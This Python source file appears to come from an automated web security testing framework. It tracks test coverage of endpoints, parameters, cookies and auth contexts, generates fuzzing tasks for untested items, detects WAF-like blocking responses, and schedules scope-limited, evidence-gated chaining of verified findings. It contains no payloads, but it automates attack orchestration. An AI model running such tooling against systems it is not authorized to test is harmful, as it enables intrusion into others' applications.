            param_entry.setdefault("categories", {}).setdefault(cat, {"status": "executed", "attempts": 0, "signals": 0})["status"] = status
            if verified and param_entry["key"] not in cat_entry["parameters"] and len(cat_entry["parameters"]) < 200:
                cat_entry["parameters"].append(param_entry["key"])
        ctx = self.record_auth_context(str(auth_context or "anonymous").lower(), authenticated=str(auth_context or "anonymous").lower() != "anonymous")
        if verified:
            ctx["verified"] = int(ctx.get("verified") or 0) + 1
            ctx["status"] = "verified"
        self._history(
            {
                "event": "verification",
                "endpoint": ep["key"],
                "verified": bool(verified),
                "category": cat,
                "promotion_tier": promotion_tier,
                "outcome": outcome,
            }
        )
        self._touch()
        self.save()
        return {"endpoint": ep, "category": cat_entry, "auth_context": ctx}

    def record_verification_from_finding(self, finding: Mapping[str, Any]) -> Dict[str, Any]:
        data = finding.get("data") if isinstance(finding.get("data"), Mapping) else {}
        param = str(data.get("param") or finding.get("param") or "") or None
        location = str(data.get("location") or finding.get("location") or "query")
        url = _finding_request_url(finding)
        method = "GET"
        for key in ("evidence_refs", "traffic"):
            for ref in finding.get(key) or []:
                if isinstance(ref, Mapping):
                    req = ref.get("request") if isinstance(ref.get("request"), Mapping) else None
                    if req:
                        if req.get("url"):
                            url = str(req.get("url"))
                        method = str(req.get("method") or method).upper()
                        break
            if url:
                break
        category = str(finding.get("category") or "generic")
        verified = bool(finding.get("verified", True))
        if str(finding.get("promotion_tier") or "") in ("lead", "needs_revalidation", "rejected"):
            verified = False
        return self.record_verification(
            finding=finding,
            verified=verified,
            url=url,
            method=method,
            param=param,
            location=location,
            category=category,
            auth_context=str(finding.get("identity") or "anonymous"),
        )

    # -- gaps and task generation ----------------------------------------
    def gaps(self, desired_categories: Optional[Sequence[str]] = None) -> List[Dict[str, Any]]:
        gaps: List[Dict[str, Any]] = []
        endpoints = self.data.get("endpoints") or {}
        params = self.data.get("parameters") or {}
        headers = self.data.get("headers") or {}
        cookies = self.data.get("cookies") or {}
        auth_contexts = self.data.get("auth_contexts") or {}
        desired_global = [str(c).lower() for c in (desired_categories or [])]

        for key, ep in endpoints.items():
            exec_status = str(ep.get("execution_status") or "not_tested")
            ver_status = str(ep.get("verification_status") or "unverified")
            url = str(ep.get("url") or "")
            method = str(ep.get("method") or "GET")
            path = str(ep.get("path") or _cov_url_path(url))
            if exec_status in ("not_tested", "mapped") and not any(
                p.get("endpoint_key") == key for p in params.values()
            ):
                gaps.append(
                    {
                        "id": f"endpoint_unexecuted:{key}",
                        "type": "endpoint_unexecuted",
                        "priority": 55 + min(20, int(ep.get("risk_score") or 0) // 5),
                        "endpoint": key,
                        "method": method,
                        "url": url,
                        "path": path,
                        "reason": f"endpoint {method} {path} mapped but never executed",
                    }
                )
            if ver_status in ("observed", "needs_verification") and exec_status == "executed":
                gaps.append(
                    {
                        "id": f"verification_pending:{key}",
                        "type": "verification_pending",
                        "priority": 70,
                        "endpoint": key,
                        "method": method,
                        "url": url,
                        "path": path,
                        "reason": f"endpoint {method} {path} has observed/needs_verification state",
                    }
                )

        for key, p in params.items():
            exec_status = str(p.get("execution_status") or "mapped")
            ver_status = str(p.get("verification_status") or "unverified")
            ep_key = str(p.get("endpoint_key") or "")
            base = {
                "endpoint": ep_key,
                "method": str(p.get("method") or "GET"),
                "url": str(p.get("url") or ""),
                "path": str(p.get("endpoint") or _cov_url_path(str(p.get("url") or ""))),
                "param": p.get("name"),
                "location": p.get("location") or "query",
            }
            if exec_status in ("mapped", "not_tested"):
                inferred_cat = "authz" if "authz" in (p.get("desired_categories") or []) else ""
                gaps.append(
                    {
                        "id": f"param_unexecuted:{key}",
                        "type": "parameter_unexecuted",
                        "priority": 60,
                        "category": inferred_cat,
                        "reason": f"parameter {p.get('location')}:{p.get('name')} never tested",
                        **base,
                    }
                )
            if ver_status in ("observed", "needs_verification") and exec_status == "executed":
                gaps.append(
                    {
                        "id": f"param_verification_pending:{key}",
                        "type": "verification_pending",
                        "priority": 72,
                        "category": next((c for c, v in (p.get("categories") or {}).items() if (v or {}).get("signals")), ""),
                        "reason": f"parameter {p.get('name')} observed signal requires verification",
                        **base,
                    }
                )
            desired = desired_global or list(p.get("desired_categories") or ["generic"])
            tested_cats = p.get("categories") or {}
            for cat in desired:
                cat_entry = tested_cats.get(cat)
                if not cat_entry or str(cat_entry.get("status") or "") in ("", "mapped", "not_tested"):
                    gaps.append(
                        {
                            "id": f"category_untested:{key}:{cat}",
                            "type": "category_untested",
                            "priority": 48 + min(12, int(p.get("attempts") or 0)),
                            "category": cat,
                            "reason": f"category {cat} not yet tested on {p.get('location')}:{p.get('name')}",
                            **base,
                        }
                    )
        for key, h in headers.items():
            if str(h.get("execution_status") or "mapped") in ("mapped", "not_tested") or not h.get("tested"):
                gaps.append(
                    {
                        "id": f"header_untested:{key}",
                        "type": "header_untested",
                        "priority": 35,
                        "header": h.get("name"),
                        "location": "header",
                        "reason": f"custom header {h.get('name')} ({h.get('direction')}) untested",
                    }
                )
        for key, c in cookies.items():
            if str(c.get("execution_status") or "mapped") in ("mapped", "not_tested") or not c.get("tested"):
                gaps.append(
                    {
                        "id": f"cookie_untested:{key}",
                        "type": "cookie_untested",
                        "priority": 38,
                        "cookie": c.get("name"),
                        "param": c.get("name"),
                        "location": "cookie",
                        "reason": f"cookie {c.get('name')} untested",
                    }
                )
        for key, ctx in auth_contexts.items():
            if bool(ctx.get("required")) and int(ctx.get("executions") or 0) == 0:
                gaps.append(
                    {
                        "id": f"auth_context_missing:{key}",
                        "type": "auth_context_missing",
                        "priority": 66 if key != "anonymous" else 45,
                        "auth_context": key,
                        "location": "cookie" if key != "anonymous" else "query",
                        "reason": f"authentication context {key} has no executed tests",
                    }
                )
        gaps.sort(key=lambda g: (-int(g.get("priority") or 0), str(g.get("id") or "")))
        return gaps

    def generate_gap_tasks(
        self,
        engine: Optional[Any] = None,
        *,
        limit: int = 10,
        phase: Optional[str] = None,
        desired_categories: Optional[Sequence[str]] = None,
    ) -> List[Dict[str, Any]]:
        """Convert coverage gaps into planner/task-engine intent dictionaries."""
        phase_name = str(phase or "middle").lower()
        gaps = self.gaps(desired_categories=desired_categories)
        type_weight = {
            "early": {
                "endpoint_unexecuted": 12, "parameter_unexecuted": 15, "header_untested": 8,
                "cookie_untested": 8, "category_untested": 10, "auth_context_missing": 7,
                "verification_pending": 2,
            },
            "middle": {
                "endpoint_unexecuted": 8, "parameter_unexecuted": 10, "category_untested": 14,
                "auth_context_missing": 10, "verification_pending": 8, "header_untested": 6,
                "cookie_untested": 6,
            },
            "late": {
                "verification_pending": 20, "category_untested": 9, "parameter_unexecuted": 6,
                "endpoint_unexecuted": 4, "auth_context_missing": 8, "header_untested": 3,
                "cookie_untested": 3,
            },
        }.get(phase_name, {})
        ranked = sorted(
            gaps,
            key=lambda g: (-(int(g.get("priority") or 0) + int(type_weight.get(g.get("type"), 0))), str(g.get("id") or "")),
        )
        tasks: List[Dict[str, Any]] = []
        target_hint = self.target or ""
        for g in ranked:
            if len(tasks) >= max(1, int(limit or 10)):
                break
            url = str(g.get("url") or "") or target_hint
            param = g.get("param") or ""
            location = str(g.get("location") or "query")
            category = str(g.get("category") or "")
            gtype = str(g.get("type") or "gap")
            if gtype == "verification_pending" or (phase_name == "late" and gtype == "verification_pending"):
                direction = "verify"
            elif category == "authz":
                direction = "authz"
            elif gtype in ("endpoint_unexecuted", "header_untested", "cookie_untested") and not param:
                direction = "map" if gtype == "endpoint_unexecuted" else "probe"
            elif gtype in ("endpoint_unexecuted", "header_untested", "cookie_untested") and not param:
                direction = "probe"
            else:
                direction = "fuzz"
            target = url
            headers_spec = None
            data_spec = None
            if target and (not param or "FUZZ" not in target):
                if param and location == "query":
                    try:
                        from urllib.parse import parse_qsl as _pqs, urlencode as _ue, urlunparse as _uu
                        p = urlparse(target)
                        pairs = _pqs(p.query, keep_blank_values=True)
                        out_pairs = []
                        replaced = False
                        for k, v in pairs:
                            if k == param and not replaced:
                                out_pairs.append((k, "FUZZ"))
                                replaced = True
                            elif k != param:
                                out_pairs.append((k, v))
                        if not replaced:
                            out_pairs.append((param, "FUZZ"))
                        target = _uu((p.scheme, p.netloc, p.path or "/", "", _ue(out_pairs), ""))
                    except Exception:
                        target = url
                elif param and location == "path":
                    try:
                        p = urlparse(target)
                        segs = [s for s in (p.path or "/").split("/")]
                        if segs:
                            segs[-1] = "FUZZ"
                        target = p._replace(path="/".join(segs)).geturl()
                    except Exception:
                        target = url
            if param and location == "form":
                form_fields = g.get("form_fields") if isinstance(g.get("form_fields"), list) else g.get("fields") if isinstance(g.get("fields"), list) else []
                pairs = []
                for fld in form_fields or []:
                    if isinstance(fld, Mapping) and fld.get("name"):
                        pairs.append((str(fld.get("name")), "FUZZ" if str(fld.get("name")) == str(param) else str(fld.get("value") if fld.get("value") not in (None, "") else "test")))
                if not pairs:
                    pairs = [(str(param), "FUZZ")]
                if not any(k == str(param) for k, _ in pairs):
                    pairs.append((str(param), "FUZZ"))
                from urllib.parse import urlencode as _ue
                data_spec = _ue(pairs)
                headers_spec = [["Content-Type", "application/x-www-form-urlencoded"]]
            elif param and location == "json":
                data_spec = json.dumps({str(param): "FUZZ"})
                headers_spec = [["Content-Type", "application/json"]]
            elif param and location == "header":
                headers_spec = [[str(param), "FUZZ"]]
            if gtype == "endpoint_unexecuted" and g.get("url"):
                target = str(g.get("url"))
            target_spec = {
                "url": target or url,
                "method": str(g.get("method") or "GET"),
                "headers": headers_spec,
                "data": data_spec,
                "keyword": "FUZZ",
                "param": param,
                "location": location,
                "category": category,
                "auth_context": g.get("auth_context") or "",
                "source": "coverage_ledger",
                "risk_score": int(g.get("priority") or 0),
            }
            summary = f"Coverage gap [{gtype}]: {g.get('reason')}"[:240]
            tasks.append(
                {
                    "summary": summary,
                    "direction": direction,
                    "target": target or url,
                    "method": str(g.get("method") or "GET"),
                    "param": param,
                    "location": location,
                    "category": category,
                    "focus": f"close coverage gap: {g.get('reason')}",
                    "priority": max(1, min(10, int(g.get("priority") or 50) // 10)),
                    "dedupe_key": f"coverage:{g.get('id')}",
                    "source": "coverage_ledger",
                    "gap_type": gtype,
                    "gap_id": g.get("id"),
                    "target_spec": target_spec,
                    "policy_source": "coverage_ledger",
                }
            )
        return tasks

    def summary(self) -> Dict[str, Any]:
        eps = self.data.get("endpoints") or {}
        params = self.data.get("parameters") or {}
        headers = self.data.get("headers") or {}
        cookies = self.data.get("cookies") or {}
        cats = self.data.get("categories") or {}
        ctxs = self.data.get("auth_contexts") or {}
        ep_executed = sum(1 for e in eps.values() if e.get("execution_status") not in ("mapped", "not_tested", None))
        ep_verified = sum(1 for e in eps.values() if e.get("verification_status") == "verified")
        param_total = len(params)
        param_tested = sum(1 for p in params.values() if p.get("execution_status") not in ("mapped", "not_tested", None))
        param_verified = sum(1 for p in params.values() if p.get("verification_status") == "verified")
        gaps = self.gaps()
        return {
            "target": self.target,
            "endpoints": {"total": len(eps), "executed": ep_executed, "verified": ep_verified},
            "parameters": {"total": param_total, "tested": param_tested, "verified": param_verified},
            "headers": {"total": len(headers), "tested": sum(1 for h in headers.values() if h.get("tested"))},
            "cookies": {"total": len(cookies), "tested": sum(1 for c in cookies.values() if c.get("tested"))},
            "categories": {
                "total": len(cats),
                "tested": sum(1 for c in cats.values() if c.get("executions")),
                "verified": [name for name, c in cats.items() if int(c.get("verified") or 0) > 0],
            },
            "auth_contexts": {
                name: {"executions": int(c.get("executions") or 0), "verified": int(c.get("verified") or 0)}
                for name, c in ctxs.items()
            },
            "gap_count": len(gaps),
            "gap_types": _count_by(gaps, "type"),
            "coverage_pct": {
                "endpoints": round(ep_executed / len(eps), 3) if eps else 0.0,
                "parameters": round(param_tested / param_total, 3) if param_total else 0.0,
            },
            "updated_at": self.data.get("updated_at"),
        }

    def to_dict(self) -> Dict[str, Any]:
        return json.loads(json.dumps(self.data))

    def save(self) -> None:
        if not self.path:
            return
        try:
            os.makedirs(os.path.dirname(os.path.abspath(self.path)), exist_ok=True)
            tmp = f"{self.path}.tmp.{os.getpid()}"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(self.data, fh, ensure_ascii=False, indent=2)
            os.replace(tmp, self.path)
        except Exception:
            pass

    def load(self) -> None:
        if not self.path or not os.path.exists(self.path):
            return
        try:
            with open(self.path, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict):
                self.data.update(data)
                for key in ("endpoints", "parameters", "headers", "cookies", "categories", "auth_contexts", "history"):
                    if not isinstance(self.data.get(key), (dict, list)):
                        self.data[key] = {} if key != "history" else []
        except Exception:
            return


# v7 canonical coverage ledger (new zipia_coverage.py is the source of truth;
# the in-file implementation above remains for backwards compatibility and is
# rebound here so all runtime callers use the canonical work-queue API).
from zipia_coverage import (  # noqa: E402
    CoverageLedger as _CanonicalCoverageLedger,
    LOCATIONS as COVERAGE_LOCATIONS,
    TEST_CLASS_MATRIX as COVERAGE_TEST_CLASS_MATRIX,
    normalize_location as normalize_coverage_location,
    required_categories_for,
)

CoverageLedger = _CanonicalCoverageLedger


def _count_by(items: Iterable[Dict[str, Any]], key: str) -> Dict[str, int]:
    out: Dict[str, int] = {}
    for item in items or []:
        val = str(item.get(key) or "unknown")
        out[val] = out.get(val, 0) + 1
    return out


def _finding_request_url(finding: Mapping[str, Any]) -> str:
    for key in ("evidence_refs", "traffic"):
        for ref in finding.get(key) or []:
            if not isinstance(ref, Mapping):
                continue
            req = ref.get("request") if isinstance(ref.get("request"), Mapping) else ref
            url = req.get("url") if isinstance(req, Mapping) else ""
            if url:
                return str(url)
    for key in ("url", "target"):
        if finding.get(key):
            return str(finding.get(key))
    blob = " ".join(str(finding.get(k) or "") for k in ("payload", "title", "evidence"))
    m = re.search(r"https?://[^\s'\"<>)\]]+", blob, re.I)
    return m.group(0) if m else ""


# ---------------------------------------------------------------------------
# v7 #5: Adaptive exploration phases + bounded evidence-gated chaining
# ---------------------------------------------------------------------------
def _phase_progress(iteration: int = 0, total: Optional[int] = None, progress: Optional[float] = None) -> float:
    if progress is not None:
        try:
            return max(0.0, min(1.0, float(progress)))
        except Exception:
            pass
    if total:
        try:
            return max(0.0, min(1.0, float(iteration) / max(1.0, float(total))))
        except Exception:
            return 0.0
    return 0.0


def _evidence_count(evidence: Any) -> int:
    if evidence is None:
        return 0
    if isinstance(evidence, (int, float)):
        return int(evidence)
    if isinstance(evidence, (list, tuple, set)):
        return len(evidence)
    if isinstance(evidence, Mapping):
        for key in ("verified_findings", "confirmed", "confirmed_findings", "count", "strong_evidence", "verified"):
            val = evidence.get(key)
            if isinstance(val, (int, float)):
                return int(val)
            if isinstance(val, (list, tuple)):
                return len(val)
    return 0


def _compute_novelty_allocation(
    phase: str,
    progress: float,
    evidence_count: int,
    gap_count: int,
    coverage_pct: float,
) -> Dict[str, Any]:
    """Conditional novelty share driven by evidence, gaps, progress and coverage."""
    base = {"early": 0.14, "middle": 0.09, "late": 0.05}.get(phase, 0.09)
    reasons = [f"base_{phase}"]
    novelty = base
    if gap_count > 0:
        bump = min(0.08, 0.04 + 0.01 * min(4, gap_count - 1))
        novelty += bump
        reasons.append(f"pending_gaps:{gap_count}")
    if evidence_count > 0:
        trim = min(0.06, 0.015 * min(4, evidence_count))
        novelty -= trim
        reasons.append(f"evidence_present:{evidence_count}")
    if evidence_count == 0 and gap_count == 0:
        novelty += 0.03
        reasons.append("no_evidence_no_gaps")
    if phase == "late" and gap_count == 0:
        novelty = min(novelty, 0.02)
        reasons.append("late_no_open_gaps")
    if phase == "early" and coverage_pct < 0.25 and evidence_count == 0:
        novelty += 0.03
        reasons.append("low_coverage_early")
    novelty = max(0.0, min(0.25, round(novelty, 3)))
    return {"novelty": novelty, "reasons": reasons}


def select_exploration_phase(
    iteration: int = 0,
    total: Optional[int] = None,
    *,
    progress: Optional[float] = None,
    coverage: Optional[Any] = None,
    evidence: Any = None,
    pending_gaps: Any = None,
) -> Dict[str, Any]:
    """Select deterministic exploration phase: early / middle / late.

    * early  = discovery + broad coverage
    * middle = evidence-backed investigation
    * late   = verification + remaining coverage gaps

    Allocations include a conditional ``novelty`` share derived from evidence,
    pending gaps, progress and coverage instead of a fixed percentage.
    """
    prog = _phase_progress(iteration, total, progress)
    ev_count = _evidence_count(evidence)
    gap_count = len(pending_gaps) if isinstance(pending_gaps, (list, tuple, set)) else int(pending_gaps or 0)
    cov_pct = 0.0
    if isinstance(coverage, Mapping):
        try:
            cov_pct = float(coverage.get("coverage_pct") or coverage.get("endpoint_coverage") or 0.0)
            if cov_pct > 1.0:
                cov_pct = cov_pct / 100.0
        except Exception:
            cov_pct = 0.0
    if prog < 0.34:
        phase = "early"
    elif prog >= 0.70:
        phase = "late"
    elif gap_count == 0 and ev_count > 0 and prog >= 0.5:
        phase = "late"
    else:
        phase = "middle"
    base_allocations = {
        "early": {"discovery": 0.45, "coverage": 0.35, "investigation": 0.10, "verification": 0.10},
        "middle": {"discovery": 0.15, "coverage": 0.25, "investigation": 0.45, "verification": 0.15},
        "late": {"discovery": 0.05, "coverage": 0.20, "investigation": 0.15, "verification": 0.60},
    }[phase]
    novelty_state = _compute_novelty_allocation(phase, prog, ev_count, gap_count, cov_pct)
    novelty = float(novelty_state["novelty"])
    scale = max(0.0, 1.0 - novelty)
    allocations = {k: round(float(v) * scale, 3) for k, v in base_allocations.items()}
    allocations["novelty"] = round(novelty, 3)
    focuses = {
        "early": "discovery_and_broad_coverage",
        "middle": "evidence_backed_investigation",
        "late": "verification_and_remaining_coverage_gaps",
    }
    rationale = {
        "early": f"progress {prog:.2f} < 0.34: prioritize discovery and broad coverage",
        "middle": f"progress {prog:.2f}: investigate evidence-backed leads and remaining coverage",
        "late": f"progress {prog:.2f}: verify observed findings and close remaining gaps",
    }[phase]
    rationale += f"; novelty allocation {allocations['novelty']:.3f} ({', '.join(novelty_state['reasons'])})"
    return {
        "phase": phase,
        "progress": round(prog, 3),
        "focus": focuses[phase],
        "allocations": allocations,
        "evidence_count": ev_count,
        "pending_gaps": gap_count,
        "coverage_pct": round(cov_pct, 3),
        "novelty_allocation": allocations["novelty"],
        "novelty_reasons": novelty_state["reasons"],
        "rationale": rationale,
    }


def _origin_of_url(url: str) -> str:
    try:
        p = urlparse(str(url or ""))
        return f"{p.scheme}://{p.netloc}" if p.scheme and p.netloc else ""
    except Exception:
        return ""


def _url_in_scope(url: str, scope_origins: Optional[Sequence[str]]) -> bool:
    if not scope_origins:
        return True
    u = str(url or "")
    if not u:
        return False
    if not u.startswith(("http://", "https://")):
        return True
    origin = _origin_of_url(u).lower().rstrip("/")
    allowed = {str(o).lower().rstrip("/") for o in scope_origins if o}
    if origin in allowed:
        return True
    host = urlparse(u).netloc.lower()
    return any(("://" not in item and item == host) for item in allowed)


# ---------------------------------------------------------------------------
# Filter-behavior trigger mapping + bounded research metadata (no sends)
# ---------------------------------------------------------------------------
WAF_LIKE_STATUSES = (403, 406, 422, 451)
_FILTER_EXTRA_MARKERS = (
    "waf",
    "filter",
    "request rejected",
    "request blocked",
    "not acceptable",
    "malformed",
    "invalid input",
    "security policy",
    "blocked",
)


def _truthy_flag(val: Any) -> bool:
    if isinstance(val, bool):
        return val
    if isinstance(val, (int, float)):
        return val != 0
    if isinstance(val, str):
        return val.strip().lower() in ("1", "true", "yes", "on", "enabled", "authorized")
    return False


def _authorized_context_flag(authorized: Any = None, context: Any = None) -> bool:
    if _truthy_flag(authorized):
        return True
    if isinstance(authorized, Mapping):
        for key in ("authorized", "authorized_test_environment", "allow_filter_probes", "authorized_probes", "filter_probe_authorized"):
            if _truthy_flag(authorized.get(key)):
                return True
    if isinstance(context, Mapping):
        for key in ("authorized", "authorized_test_environment", "allow_filter_probes", "authorized_probes", "filter_probe_authorized"):
            if _truthy_flag(context.get(key)):
                return True
    return False


def detect_filter_behavior(response: Any = None) -> Dict[str, Any]:
    """Deterministically detect WAF/filter-like response behavior."""
    if not isinstance(response, Mapping):
        return {"triggered": False, "status": None, "markers": [], "reasons": []}
    status_raw = response.get("status")
    if status_raw is None:
        status_raw = response.get("status_code")
    try:
        status = int(status_raw) if status_raw is not None else None
    except Exception:
        status = None
    body = ""
    for key in ("body", "body_snippet", "snippet", "content", "text"):
        val = response.get(key)
        if isinstance(val, (bytes, bytearray)):
            val = val.decode("utf-8", "replace")
        if isinstance(val, str) and val:
            body = val
            break
    low = body.lower()
    markers = []
    for marker in tuple(FILTER_BODY_MARKERS) + _FILTER_EXTRA_MARKERS:
        if marker and marker in low and marker not in markers:
            markers.append(marker)
        if len(markers) >= 6:
            break
    signals = response.get("signals") if isinstance(response.get("signals"), (list, tuple)) else []
    for sig in signals[:8]:
        low_sig = str(sig).lower()
        if any(tok in low_sig for tok in ("waf", "filter", "blocked", "rejected", "forbidden")):
            if str(sig)[:60] not in markers:
                markers.append(str(sig)[:60])
    reasons: List[str] = []
    if status in WAF_LIKE_STATUSES:
        reasons.append(f"status_{status}")
    if markers:
        reasons.append("body_or_signal_marker")
    if bool(response.get("waf_like") or response.get("filter_behavior_enforced")):
        reasons.append("explicit_filter_flag")
    return {
        "triggered": bool(reasons),
        "status": status,
        "markers": markers[:6],
        "reasons": reasons,
        "baseline_like": bool(response.get("baseline_like")),
    }


def _compact_bound_ref(entry: Any) -> Optional[Dict[str, Any]]:
    """Return a compact bound request/response evidence record, else None."""
    if not isinstance(entry, Mapping):
        return None
    req = entry.get("request") if entry.get("request") is not None else (
        entry.get("http_request") if entry.get("http_request") is not None else entry.get("request_snapshot")
    )
    resp = entry.get("response") if entry.get("response") is not None else (
        entry.get("http_response") if entry.get("http_response") is not None else entry.get("response_snapshot")
    )
    if req and resp:
        req_m = req if isinstance(req, Mapping) else {}
        resp_m = resp if isinstance(resp, Mapping) else {}
        body = ""
        for key in ("body", "body_snippet", "snippet", "content"):
            val = resp_m.get(key)
            if isinstance(val, (bytes, bytearray)):
                val = val.decode("utf-8", "replace")
            if isinstance(val, str) and val:
                body = val
                break
        return {
            "purpose": str(entry.get("purpose") or "")[:40],
            "request": {
                "method": str(req_m.get("method") or "")[:12],
                "url": str(req_m.get("url") or req_m.get("path") or "")[:300],
            },
            "response": {
                "status": resp_m.get("status") if resp_m.get("status") is not None else resp_m.get("status_code"),
                "length": resp_m.get("length") if resp_m.get("length") is not None else (len(body) if body else None),
                "body_hash": hashlib.sha256(body.encode("utf-8", "replace")).hexdigest()[:16] if body else "",
            },
        }
    # Nested data/evidence mapping.
    for key in ("data", "evidence", "detail"):
        nested = entry.get(key)
        if isinstance(nested, Mapping):
            got = _compact_bound_ref(nested)
            if got:
                return got
    # Flat request/response evidence fields.
    req_url = entry.get("request_url") or entry.get("url")
    status = entry.get("response_status") if entry.get("response_status") is not None else entry.get("status")
    if req_url and status is not None and (
        entry.get("method") or entry.get("response_body") is not None or entry.get("body") is not None or entry.get("length") is not None
    ):
        body = entry.get("response_body") or entry.get("body") or ""
        if isinstance(body, (bytes, bytearray)):
            body = body.decode("utf-8", "replace")
        return {
            "purpose": str(entry.get("purpose") or "")[:40],
            "request": {"method": str(entry.get("method") or "GET")[:12], "url": str(req_url)[:300]},
            "response": {
                "status": status,
                "length": entry.get("length") if entry.get("length") is not None else (len(str(body)) if body else None),
                "body_hash": hashlib.sha256(str(body).encode("utf-8", "replace")).hexdigest()[:16] if body else "",
            },
        }
    return None


def _extract_bound_evidence(obj: Any) -> List[Dict[str, Any]]:
    if not isinstance(obj, Mapping):
        return []
    found: List[Dict[str, Any]] = []
    containers = [obj]
    data = obj.get("data")
    if isinstance(data, Mapping):
        containers.append(data)
    for holder in containers:
        for key in ("evidence_refs", "evidence_entries", "traffic", "evidence"):
            val = holder.get(key)
            if isinstance(val, (list, tuple)):
                for item in val:
                    got = _compact_bound_ref(item)
                    if got:
                        found.append(got)
            elif isinstance(val, Mapping):
                got = _compact_bound_ref(val)
                if got:
                    found.append(got)
            if len(found) >= 4:
                return found[:4]
    poc = obj.get("poc") if isinstance(obj.get("poc"), Mapping) else {}
    if poc:
        got = _compact_bound_ref(poc)
        if got:
            found.append(got)
        elif poc.get("request") and (poc.get("response") or poc.get("status") is not None):
            got = _compact_bound_ref({"request": poc.get("request"), "response": poc.get("response") or {"status": poc.get("status")}, "purpose": "poc"})
            if got:
                found.append(got)
    return found[:4]


def _compact_transition_evidence(candidate: Any) -> Dict[str, Any]:
    if not isinstance(candidate, Mapping):
        return {"candidate": str(candidate or "")[:200], "bound_evidence": []}
    bound = _extract_bound_evidence(candidate)
    out: Dict[str, Any] = {
        "bound_evidence": bound[:2],
        "method": str(candidate.get("method") or "GET")[:12],
        "url": str(candidate.get("url") or candidate.get("target") or "")[:300],
        "stage": str(candidate.get("stage") or candidate.get("chain_stage") or "")[:80],
        "payload": str(candidate.get("payload") or "")[:160],
        "signals": [str(s)[:80] for s in (candidate.get("signals") or [])[:6]] if isinstance(candidate.get("signals"), (list, tuple)) else [],
    }
    if candidate.get("observation"):
        out["observation"] = str(candidate.get("observation"))[:200]
    return out


class ChainScheduler:
    """Bounded, evidence-gated chaining scheduler.

    A chain may only proceed from a verified prerequisite with bound
    request/response evidence, to an in-scope candidate, within max depth and
    resource budgets. Chains are deduplicated and carry provenance records plus
    a bounded, serializable activity log.
    """

    def __init__(
        self,
        scope_origins: Optional[Sequence[str]] = None,
        *,
        max_depth: int = 2,
        resource_budget: Optional[Mapping[str, Any]] = None,
    ) -> None:
        self.scope_origins = [str(o) for o in (scope_origins or []) if o]
        try:
            self.max_depth = max(1, int(max_depth or 2))
        except Exception:
            self.max_depth = 2
        rb = dict(resource_budget or {})
        self.limits = {
            "max_tasks": int(rb.get("max_tasks", rb.get("max_chains", 20)) or 20),
            "max_requests": int(rb.get("max_requests", 100) or 100),
        }
        self.used = {"tasks": 0, "requests": 0}
        self.decisions: List[Dict[str, Any]] = []
        self.max_activity_entries = max(1, int(rb.get("max_activity_entries", 500) or 500))
        self.activity_log: List[Dict[str, Any]] = []
        self.provenance: List[Dict[str, Any]] = []
        self._scheduled_keys: set = set()
        self._chain_counter = 0

    @property
    def chains(self) -> List[Dict[str, Any]]:
        return self.provenance

    def activity(self, limit: Optional[int] = None) -> List[Dict[str, Any]]:
        entries = self.activity_log
        if limit is not None:
            try:
                entries = self.activity_log[-max(0, int(limit)):]
            except Exception:
                entries = self.activity_log
        return [dict(e) for e in entries]

    def activity_log_entries(self) -> List[Dict[str, Any]]:
        return self.activity()

    def provenance_records(self, limit: Optional[int] = None) -> List[Dict[str, Any]]:
        entries = self.provenance
        if limit is not None:
            try:
                entries = self.provenance[-max(0, int(limit)):]
            except Exception:
                entries = self.provenance
        return [dict(e) for e in entries]

    def _log_activity(self, event: str, **fields: Any) -> Dict[str, Any]:
        entry: Dict[str, Any] = {"at": _utcnow_iso(), "event": str(event)[:60]}
        for key, val in fields.items():
            if isinstance(val, (dict, list, tuple)):
                try:
                    entry[key] = json.loads(json.dumps(val, ensure_ascii=False, default=str))
                except Exception:
                    entry[key] = str(val)[:200]
            elif isinstance(val, str):
                entry[key] = val[:300]
            else:
                entry[key] = val
        self.activity_log.append(entry)
        if len(self.activity_log) > self.max_activity_entries:
            self.activity_log = self.activity_log[-self.max_activity_entries:]
        return entry

    def snapshot(self) -> Dict[str, Any]:
        """Serializable scheduler state (bounded logs/provenance/decisions)."""
        return {
            "limits": dict(self.limits),
            "used": dict(self.used),
            "max_depth": self.max_depth,
            "scope_origins": list(self.scope_origins),
            "decisions": list(self.decisions[-self.max_activity_entries:]),
            "provenance": [dict(p) for p in self.provenance],
            "activity_log": self.activity(),
        }

    def _prerequisite_id(self, prerequisite: Any) -> str:
        if not isinstance(prerequisite, Mapping):
            return ""
        return str(prerequisite.get("finding_id") or prerequisite.get("id") or prerequisite.get("key") or "")

    def verify_prerequisite(self, prerequisite: Any, ledger: Optional[CoverageLedger] = None) -> Dict[str, Any]:
        if not isinstance(prerequisite, Mapping):
            out = {"ok": False, "reason": "prerequisite_missing", "prerequisite_id": "", "bound_evidence": []}
            self._log_activity("prerequisite_check", ok=False, reason=out["reason"])
            return out
        pid = self._prerequisite_id(prerequisite)
        verified = bool(prerequisite.get("verified") or prerequisite.get("confirmed") or prerequisite.get("promotion_tier") in ("confirmed", "corroborated"))
        if not verified:
            out = {"ok": False, "reason": "prerequisite_not_verified", "prerequisite_id": pid, "bound_evidence": []}
            self._log_activity("prerequisite_check", ok=False, reason=out["reason"], prerequisite_id=pid)
            return out
        bound = _extract_bound_evidence(prerequisite)
        source = "finding_evidence"
        if not bound and ledger is not None:
            url = _finding_request_url(prerequisite)
            cat = str(prerequisite.get("category") or "").lower()
            for ep in (ledger.data.get("endpoints") or {}).values():
                if url and ep.get("url") and urlparse(url).path == urlparse(ep.get("url") or "").path and ep.get("verification_status") == "verified":
                    bound = [{
                        "purpose": "ledger_endpoint_verification",
                        "request": {"method": str(ep.get("method") or "GET"), "url": str(ep.get("url") or "")[:300]},
                        "response": {"status": ep.get("last_status"), "length": ep.get("last_length"), "body_hash": str(ep.get("last_body_hash") or "")[:16]},
                    }]
                    source = "ledger"
                    break
            if not bound:
                for p in (ledger.data.get("parameters") or {}).values():
                    if cat and cat in (p.get("categories") or {}) and (p.get("categories") or {}).get(cat, {}).get("status") == "verified":
                        bound = [{
                            "purpose": "ledger_parameter_verification",
                            "request": {"method": str(p.get("method") or "GET"), "url": str(p.get("url") or "")[:300]},
                            "response": {"status": (p.get("categories") or {}).get(cat, {}).get("last_status")},
                        }]
                        source = "ledger"
                        break
        if not bound:
            # Evidence ids or unbound strings are not bound request/response evidence.
            out = {
                "ok": False,
                "reason": "prerequisite_missing_bound_evidence",
                "prerequisite_id": pid,
                "bound_evidence": [],
                "evidence_source": "",
            }
            self._log_activity("prerequisite_check", ok=False, reason=out["reason"], prerequisite_id=pid)
            return out
